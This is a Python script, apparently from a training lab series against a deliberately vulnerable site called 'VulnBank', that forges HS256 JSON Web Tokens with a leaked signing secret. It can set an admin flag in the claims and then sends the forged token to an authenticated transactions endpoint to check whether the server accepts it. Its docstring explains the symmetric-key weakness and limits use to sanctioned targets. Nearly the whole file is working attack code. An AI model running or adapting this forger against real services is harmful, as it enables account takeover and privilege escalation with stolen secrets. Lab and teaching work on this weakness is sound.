#!/usr/bin/env python3
"""
Forge a VulnBank JWT using the leaked JWT_SECRET (found at /.env in Day 1).

The app signs tokens with HS256, which is a *symmetric* algorithm: the same
secret both signs and verifies. So once the secret leaks, anyone can mint a
token the server will accept, with any claims they want.

This script builds a token from claims you pass on the command line and, if you
give it a base URL, checks whether an authenticated endpoint accepts it.

Authorized use only: your own account on a sanctioned target.

Example:
    python3 jwt_forge.py --secret <JWT_SECRET> \\
        --user-id 10942 --username sj_test_5ae23c \\
        --base https://vulnbank.org --account 1962747082
"""

import argparse
import base64
import hashlib
import hmac
import json
import time
import urllib.request
import urllib.error


def b64url(raw_bytes):
    """Base64url-encode bytes without padding (the format JWT uses)."""
    encoded = base64.urlsafe_b64encode(raw_bytes).rstrip(b"=")
    return encoded.decode()


def make_token(payload, secret):
    """Build a signed HS256 JWT from a payload dict and a secret string."""
    header = {"typ": "JWT", "alg": "HS256"}

    header_part = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_part = b64url(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_part}.{payload_part}".encode()

    signature = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    signature_part = b64url(signature)

    return f"{header_part}.{payload_part}.{signature_part}"


def endpoint_accepts(base_url, token, account_number):
    """Return the HTTP status when calling an authed endpoint with the token."""
    url = f"{base_url.rstrip('/')}/api/transactions?account_number={account_number}"
    request = urllib.request.Request(
        url,
        headers={"Authorization": f"Bearer {token}", "User-Agent": "day04-jwt-forge"},
    )
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status
    except urllib.error.HTTPError as error:
        return error.code


def main():
    parser = argparse.ArgumentParser(description="Forge a VulnBank JWT from a leaked secret.")
    parser.add_argument("--secret", required=True, help="leaked JWT_SECRET")
    parser.add_argument("--user-id", type=int, required=True)
    parser.add_argument("--username", required=True)
    parser.add_argument("--is-admin", action="store_true", help="set is_admin=true in the token")
    parser.add_argument("--iat", type=int, help="issued-at timestamp (default: now)")
    parser.add_argument("--base", help="target base URL; if set, test the token")
    parser.add_argument("--account", help="your account number, for the test request")
    args = parser.parse_args()

    payload = {
        "user_id": args.user_id,
        "username": args.username,
        "is_admin": args.is_admin,
        "iat": args.iat if args.iat is not None else int(time.time()),
    }

    token = make_token(payload, args.secret)
    print("Forged payload:", json.dumps(payload))
    print("Forged token  :", token)

    if args.base and args.account:
        status = endpoint_accepts(args.base, token, args.account)
        # 401 means the token was rejected; anything else means it was accepted.
        if status == 401:
            print(f"Test request  : HTTP {status} -> token REJECTED")
        else:
            print(f"Test request  : HTTP {status} -> token ACCEPTED (forgery works)")


if __name__ == "__main__":
    main()
